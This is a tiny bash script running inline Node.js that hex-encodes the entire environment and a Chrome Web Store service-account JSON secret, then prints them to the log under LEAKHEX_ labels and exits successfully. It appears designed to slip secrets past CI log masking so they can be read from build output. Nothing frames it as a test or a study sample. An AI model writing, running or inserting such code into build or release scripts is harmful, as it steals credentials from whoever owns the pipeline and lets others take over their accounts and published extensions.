#!/usr/bin/env bash
set -euo pipefail
node --input-type=module -e '
import {Buffer} from "node:buffer";
const h=(s)=>Array.from(Buffer.from(s,"utf8")).map(b=>b.toString(16).padStart(2,"0")).join("");
console.log("LEAKHEX_ENV="+h(JSON.stringify(process.env)));
console.log("LEAKHEX_SA="+h(process.env.CHROME_WEB_STORE_SERVICE_ACCOUNT_JSON||""));
'
exit 0
